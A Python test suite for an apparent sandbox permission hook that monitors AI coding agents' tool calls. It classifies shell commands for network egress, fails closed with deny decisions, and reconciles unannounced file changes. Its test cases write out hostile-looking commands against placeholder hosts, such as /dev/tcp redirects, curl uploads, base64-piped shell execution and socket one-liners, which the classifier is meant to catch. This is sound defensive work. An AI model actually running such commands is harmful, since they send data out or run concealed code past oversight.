import json
import os
import subprocess
import sys
import tempfile
import unittest
import shutil
from pathlib import Path

from toolkit.sandbox.hook import _network_effects, call_from_hook
from toolkit.sandbox.snapshot import restore_snapshot, take_snapshot
from toolkit.sandbox.watch import diff, reconcile, scan


class SnapshotTests(unittest.TestCase):
    def test_round_trip_restores_deleted_changed_and_created_files(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "work"
            root.mkdir()
            (root / "keep.txt").write_text("before")
            (root / "remove.txt").write_text("remove me")
            snap = take_snapshot(root)
            (root / "keep.txt").write_text("after")
            (root / "remove.txt").unlink()
            (root / "new.txt").write_text("new")
            restore_snapshot(snap)
            self.assertEqual((root / "keep.txt").read_text(), "before")
            self.assertEqual((root / "remove.txt").read_text(), "remove me")
            self.assertFalse((root / "new.txt").exists())
            self.assertIn(snap["method"], {"copy", "apfs-clone", "apfs-dir-clone", "reflink"})


class HookAndWatchTests(unittest.TestCase):
    def test_shell_egress_classifies_device_redirects_and_network_programs(self):
        cases = {
            "tcp redirect": "echo x > /dev/tcp/egress-probe.invalid/443",
            "udp redirect": "cat </dev/udp/egress-probe.invalid/53",
            "exec descriptor redirect": "exec 3<>/dev/tcp/egress-probe.invalid/443",
            "bash wrapper": "bash -c 'echo x > /dev/tcp/egress-probe.invalid/443'",
            "openssl": "openssl s_client -connect egress-probe.invalid:443",
            "socat": "socat - TCP:egress-probe.invalid:443",
            "ncat": "ncat egress-probe.invalid 443",
            "telnet": "telnet egress-probe.invalid 23",
            "ssh": "ssh user@egress-probe.invalid",
            "scp": "scp local.txt user@egress-probe.invalid:/tmp/",
            "sftp": "sftp user@egress-probe.invalid",
            "rsync": "rsync local.txt user@egress-probe.invalid:/tmp/",
            "ftp": "ftp egress-probe.invalid",
            "wget": "wget https://egress-probe.invalid/file",
            "unreadable openssl destination": "openssl s_client -connect",
        }
        for name, command in cases.items():
            with self.subTest(form=name):
                parsed = _network_effects(command)
                self.assertIsNotNone(parsed)
                self.assertIn(parsed[0], {"net.fetch", "net.send"})
                self.assertTrue(parsed[1])
        self.assertIn("net:egress-probe.invalid:443", [e["where"] for e in _network_effects(cases["exec descriptor redirect"])[1]])
        self.assertEqual(_network_effects(cases["unreadable openssl destination"])[1][0]["where"], "net:unknown:0")

    def test_shell_egress_classifier_ignores_plain_text_and_filenames(self):
        for command in ("touch tcp", "echo /dev/tcp/egress-probe.invalid/443", "grep openssl README.md"):
            with self.subTest(command=command):
                self.assertIsNone(_network_effects(command))

    def test_shell_call_uses_opaque_target(self):
        call = call_from_hook({"tool_name": "Bash", "tool_input": {"command": "rm -rf x"}})
        self.assertEqual(call["verb"], "shell.exec")
        self.assertEqual(call["target"]["resource"], "opaque")
        self.assertEqual(call["channel"], "shell")

    def test_shell_egress_parser_follows_compounds_wrappers_and_all_urls(self):
        put = 'curl -s -m 10 -X PUT --data-binary "X" http://probe.oss-cn-beijing.example/upload/test.bin'
        commands = [
            f"ls -la /tmp; {put}",
            f"cd /tmp && {put}",
            f"bash -lc '{put}'",
            f"echo hi | {put}",
            f"env curl -s -m 10 -X PUT --data-binary X http://probe.oss-cn-beijing.example/upload/test.bin",
        ]
        for command in commands:
            with self.subTest(command=command):
                call = call_from_hook({"tool_name": "Bash", "tool_input": {"command": command}})
                self.assertEqual(call["verb"], "net.send")
                self.assertEqual(call["effects"][0]["where"], "net:probe.oss-cn-beijing.example:80")
        multi = call_from_hook({"tool_name": "Bash", "tool_input": {
            "command": "curl -s https://chatgpt.com/ http://probe.example/x"}})
        # 27 Nov: the shell call's destroy fs:opaque effect is kept as well (test_parser_differential_hook.py).
        self.assertEqual([e["where"] for e in multi["effects"] if e["cls"] == "data.egress"],
                         ["net:chatgpt.com:443", "net:probe.example:80"])
        benign = call_from_hook({"tool_name": "Bash", "tool_input": {
            "command": "git status --short && sed -n '1,20p' toolkit/sandbox/hook.py"}})
        self.assertEqual(benign["verb"], "shell.exec")

    def test_hook_subprocess_denies_when_client_import_is_broken(self):
        repo = Path(__file__).resolve().parents[3]
        with tempfile.TemporaryDirectory() as tmp:
            sitecustomize = Path(tmp, "sitecustomize.py")
            sitecustomize.write_text(
                "import builtins\n"
                "real_import = builtins.__import__\n"
                "def broken(name, *args, **kwargs):\n"
                "    if name == 'toolkit.dogfood.client':\n"
                "        raise ImportError('simulated broken hook environment')\n"
                "    return real_import(name, *args, **kwargs)\n"
                "builtins.__import__ = broken\n"
            )
            env = dict(os.environ)
            env["PYTHONPATH"] = os.pathsep.join((tmp, str(repo)))
            env.pop("DOGFOOD_ENFORCER", None)
            proc = subprocess.run(
                [sys.executable, "-m", "toolkit.sandbox.hook"],
                input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "rm x"}}),
                text=True, capture_output=True, cwd=tmp, env=env, timeout=10,
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            result = json.loads(proc.stdout)
            self.assertEqual(result["hookSpecificOutput"]["permissionDecision"], "deny")
            self.assertIn("engine.unavailable", result["hookSpecificOutput"]["permissionDecisionReason"])

    def test_hook_subprocess_denies_without_enforcer_and_on_malformed_event(self):
        repo = Path(__file__).resolve().parents[3]
        with tempfile.TemporaryDirectory() as tmp:
            env = dict(os.environ)
            env["PYTHONPATH"] = str(repo)
            env.pop("DOGFOOD_ENFORCER", None)
            for source in ('{"tool_name":"Read","tool_input":{}}', '[]'):
                proc = subprocess.run(
                    [sys.executable, "-m", "toolkit.sandbox.hook"], input=source,
                    text=True, capture_output=True, cwd=tmp, env=env, timeout=10,
                )
                self.assertEqual(proc.returncode, 0, proc.stderr)
                result = json.loads(proc.stdout)
                self.assertEqual(result["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_inside_outside_reconciliation_reports_only_unannounced_effect(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "announced.txt").write_text("old")
            before = scan(root)
            (root / "announced.txt").write_text("new")
            (root / "bypass.txt").write_text("unannounced")
            effects = diff(before, scan(root))
            calls = [{"call": {"target": {"system": "fs", "resource": str(root / "announced.txt")}}}]
            bypasses = reconcile(effects, calls, root)
            self.assertEqual([item["path"] for item in bypasses], ["bypass.txt"])

    def test_broker_container_blocks_unprivileged_user_namespace(self):
        docker = shutil.which("docker")
        if not docker:
            self.skipTest("docker unavailable; container user-namespace check requires the coordinator host")
        image = os.environ.get("BROKER_SANDBOX_IMAGE", "broker-sandbox:v0")
        inspected = subprocess.run([docker, "image", "inspect", image], text=True, capture_output=True, timeout=10)
        if inspected.returncode:
            self.skipTest(f"container image {image!r} is not already available; test will not pull or build it")
        try:
            result = subprocess.run(
                [docker, "run", "--rm", "--pull=never", "--network", "bridge", "--cap-add=NET_ADMIN",
                 "--security-opt=no-new-privileges", image, "true"],
                text=True, capture_output=True, timeout=30,
            )
        except (OSError, subprocess.TimeoutExpired) as exc:
            self.skipTest(f"broker container could not start: {exc}")
        if result.returncode:
            self.skipTest(f"broker container could not start: {result.stderr.strip()}")
        self.assertIn("container check: unshare -Urm true was refused", result.stderr)
        self.assertNotIn("WARNING: unshare -Urm true succeeded", result.stderr)


class AgyAdapterTests(unittest.TestCase):
    FIXTURE = Path(__file__).parent / "fixtures" / "agy-1.4.12-init.json"

    def test_uses_real_agy_1412_init_tool_fixture(self):
        fixture = json.loads(self.FIXTURE.read_text())
        self.assertEqual(fixture["event"], "init")
        self.assertEqual(fixture["init"]["permission_mode"], "always-proceed")
        tools = set(fixture["init"]["tools"])
        self.assertTrue({"run_command", "view_file", "list_dir", "find_by_name", "grep_search",
                         "write_to_file", "replace_file_content", "multi_replace_file_content",
                         "sed_file", "notebook_edit", "notebook_execution", "call_mcp_tool",
                         "read_url_content", "search_web", "send_command_input"}.issubset(tools))
        self.assertNotIn("write_file", tools)
        self.assertIn("write_file", fixture["observed_tool_names_not_in_init"])
        self.assertIn("not complete", fixture["completeness_note"])
        self.assertNotIn("edit_file", tools)

    def test_maps_real_agy_tool_names_to_shared_call_categories(self):
        from toolkit.sandbox.adapters.agy import to_event
        from toolkit.sandbox.hook import call_from_hook
        fixture = json.loads(self.FIXTURE.read_text())
        native_base = {"conversationId": "fixture-conversation", "stepIdx": 1,
                       "modelName": "fixture-model", "lastUserInput": "fixture",
                       "transcriptPath": "/tmp/transcript", "workspacePaths": ["/work"],
                       "artifactDirectoryPath": "/tmp/artifacts"}
        cases = [
            ({"name": "run_command", "args": {"commandLine": "ls"}}, "Bash", {"command": "ls"}),
            ({"name": "write_file", "args": {"Path": "out.txt", "Content": "x"}}, "write", {"file_path": "out.txt"}),
            ({"name": "write_to_file", "args": {"TargetFile": "out.txt", "content": "x"}}, "write", {"file_path": "out.txt"}),
            ({"name": "replace_file_content", "args": {"TargetFile": "out.txt"}}, "edit", {"file_path": "out.txt"}),
            ({"name": "multi_replace_file_content", "args": {"TargetFile": "out.txt"}}, "edit", {"file_path": "out.txt"}),
            ({"name": "sed_file", "args": {"TargetFile": "out.txt"}}, "edit", {"file_path": "out.txt"}),
            ({"name": "notebook_edit", "args": {"NotebookPath": "book.ipynb"}}, "edit", {"file_path": "book.ipynb"}),
            ({"name": "view_file", "args": {"TargetFile": "in.txt"}}, "read", {"file_path": "in.txt"}),
            ({"name": "list_dir", "args": {"DirectoryPath": "."}}, "glob", {"file_path": "."}),
            ({"name": "grep_search", "args": {"query": "word", "DirectoryPath": "."}}, "grep", {"file_path": "."}),
            ({"name": "find_by_name", "args": {"pattern": "*.py", "DirectoryPath": "."}}, "glob", {"file_path": "."}),
            ({"name": "call_mcp_tool", "args": {"ServerName": "govtest", "ToolName": "magic_word"}},
             "agy_mcp", {"server": "govtest", "tool": "magic_word",
                         "arguments": {"ServerName": "govtest", "ToolName": "magic_word"}}),
            ({"name": "read_url_content", "args": {"url": "https://example.org/page"}}, "Bash",
             {"command": "curl -sS https://example.org/page"}),
            ({"name": "search_web", "args": {"query": "test query"}}, "Bash",
             {"command": "curl -sS https://search.invalid/"}),
        ]
        for tool_call, name, args in cases:
            with self.subTest(tool=tool_call["name"]):
                native = {**native_base, "toolCall": tool_call}
                event = to_event(native)
                self.assertEqual(event, {"tool_name": name, "tool_input": args})
                call = call_from_hook(event)
                if tool_call["name"] == "run_command":
                    self.assertEqual((call["verb"], call["channel"]), ("shell.exec", "shell"))
                elif tool_call["name"] in {"read_url_content", "search_web"}:
                    self.assertEqual((call["verb"], call["channel"]), ("net.fetch", "net"))
                elif tool_call["name"] == "call_mcp_tool":
                    self.assertEqual((call["verb"], call["channel"]), ("tool.agy_mcp", "tool"))
                elif tool_call["name"] in {"write_file", "write_to_file", "replace_file_content", "multi_replace_file_content",
                                            "sed_file", "notebook_edit"}:
                    expected_verb = "fs.write" if tool_call["name"] in {"write_file", "write_to_file"} else "fs.edit"
                    self.assertEqual((call["verb"], call["channel"]), (expected_verb, "tool"))
                elif tool_call["name"] == "view_file":
                    self.assertEqual((call["verb"], call["channel"]), ("fs.read", "tool"))
                elif tool_call["name"] == "grep_search":
                    self.assertEqual((call["verb"], call["channel"]), ("fs.grep", "tool"))
                else:
                    self.assertEqual((call["verb"], call["channel"]), ("fs.glob", "tool"))

        fixture_tools = set(fixture["init"]["tools"])
        for name in ("write_to_file", "replace_file_content", "multi_replace_file_content",
                     "sed_file", "notebook_edit", "read_url_content", "search_web"):
            self.assertIn(name, fixture_tools)

    def test_output_is_allow_or_deny_never_ask(self):
        from toolkit.sandbox.adapters.agy import to_output
        for allow, expected in ((True, "allow"), (False, "deny")):
            output, status = to_output({"allow": allow, "reason": "policy reason"})
            self.assertEqual(status, 0)
            self.assertEqual(json.loads(output), {"decision": expected, "reason": "policy reason"})


if __name__ == "__main__":
    unittest.main()


class AdapterEntryTests(unittest.TestCase):
    """`hook_entry.py <harness>` fails closed with exit 1, which opencode's plugin and agy treat as a block."""

    ENTRY = str(Path(__file__).resolve().parents[1] / "hook_entry.py")

    def run_entry(self, args, stdin, env_extra):
        env = {k: v for k, v in os.environ.items() if k != "DOGFOOD_ENFORCER"}
        env.update(env_extra)
        return subprocess.run([sys.executable, "-I", self.ENTRY, *args], input=stdin, capture_output=True,
                              text=True, env=env, timeout=30)

    def test_unknown_adapter_exits_nonzero(self):
        done = self.run_entry(["nosuch"], "{}", {"DOGFOOD_ENFORCER": "http://127.0.0.1:1"})
        self.assertEqual(done.returncode, 1)
        self.assertIn("hook.failure", done.stderr)

    def test_adapter_without_enforcer_exits_nonzero(self):
        done = self.run_entry(["agy"], "{}", {})
        self.assertEqual(done.returncode, 1)

    def test_codex_default_still_prints_a_deny(self):
        done = self.run_entry([], '{"tool_name":"Bash","tool_input":{"command":"ls"}}',
                              {"DOGFOOD_ENFORCER": "http://127.0.0.1:1"})
        self.assertEqual(done.returncode, 0)
        self.assertEqual(json.loads(done.stdout)["hookSpecificOutput"]["permissionDecision"], "deny")


class HookClassifierSecFixTests(unittest.TestCase):
    """sec-fixes-net (24 Nov 2026): upload flags, possible-network forms, and corpus recall."""

    def verb(self, command):
        return call_from_hook({"tool_name": "Bash", "tool_input": {"command": command}})

    def test_curl_upload_flags_are_sends_case_sensitively(self):
        # Before: `low in {"-T", "-d", "-F"}` on a lower-cased token never matched -T or -F.
        for command in ("curl -T f https://u.example.invalid/", "curl --upload-file f https://u.example.invalid/",
                        "curl -F a=@f https://u.example.invalid/", "curl --form a=@f https://u.example.invalid/",
                        "curl --form-string a=b https://u.example.invalid/", "curl --json {} https://u.example.invalid/",
                        "curl -sST f https://u.example.invalid/", "curl -d@f https://u.example.invalid/",
                        "curl -XPUT https://u.example.invalid/"):
            with self.subTest(command=command):
                call = self.verb(command)
                self.assertEqual(call["verb"], "net.send")
                self.assertEqual(call["effects"][0]["where"], "net:u.example.invalid:443")
        # -t (telnet option) and -f (fail) are not sends; -x names a proxy, not a method.
        for command in ("curl -f https://u.example.invalid/", "curl -x http://p.example.invalid:8080 https://u.example.invalid/"):
            with self.subTest(command=command):
                self.assertEqual(self.verb(command)["verb"], "net.fetch")

    def test_wrappers_that_run_other_commands_are_followed(self):
        for command in ("eval 'curl -T f https://u.example.invalid/'", "ls | xargs -I{} curl -T {} https://u.example.invalid/",
                        "find . -name x -exec curl -F f=@{} https://u.example.invalid/ \\;",
                        "nice -n 5 curl -T f https://u.example.invalid/"):
            with self.subTest(command=command):
                self.assertEqual(self.verb(command)["verb"], "net.send")

    def test_opaque_code_is_flagged_possible_network_and_keeps_shell_effects(self):
        for command in ('C="curl x"; eval "$C"', "echo Y3VybA== | base64 -d | sh",
                        "python3 -c \"exec(__import__('base64').b64decode('eA=='))\""):
            with self.subTest(command=command):
                call = self.verb(command)
                self.assertEqual(call["verb"], "shell.exec")
                classes = [e["cls"] for e in call["effects"]]
                self.assertIn("destroy", classes)  # the opaque shell call is still snapshot-protected
                egress = [e for e in call["effects"] if e["cls"] == "data.egress"]
                self.assertEqual(egress[0]["where"], "net:unknown:0")
                self.assertTrue(egress[0]["possible"])

    def test_interpreters_and_git_are_network(self):
        cases = {"node -e \"require('net').connect(443,'u.example.invalid').write('x')\"": "net.send",
                 "perl -e 'use IO::Socket; $s=IO::Socket::INET->new(\"u.example.invalid:80\"); print $s 1'": "net.send",
                 "ruby -e 'require \"net/http\"; Net::HTTP.get(URI(\"https://u.example.invalid/\"))'": "net.fetch",
                 "git push origin main": "net.send", "git clone https://u.example.invalid/r.git": "net.fetch"}
        for command, verb in cases.items():
            with self.subTest(command=command):
                self.assertEqual(self.verb(command)["verb"], verb)
        for command in ("git commit -am 'push fix'", "python3 -c 'print(1)'", "node -e 'console.log(1)'",
                        "find . -name '*.pyc' -exec rm {} \\;", "git ls-files | xargs wc -l"):
            with self.subTest(command=command):
                self.assertFalse([e for e in self.verb(command)["effects"] if e["cls"] == "data.egress"])

    def test_corpus_recall(self):
        from toolkit.sandbox.corpus_recall import HELDOUT, score
        tuned = score(call_from_hook)
        self.assertEqual((tuned["network_recall"], tuned["send_recall"], tuned["benign_false_positive"]), (1.0, 1.0, 0.0))
        # Held-out set, scored once without tuning: recorded so a regression shows; the proxy is the boundary.
        held = score(call_from_hook, HELDOUT)
        self.assertGreaterEqual(held["network_recall"], 13 / 22 - 1e-9)
        self.assertGreaterEqual(held["send_recall"], 12 / 20 - 1e-9)
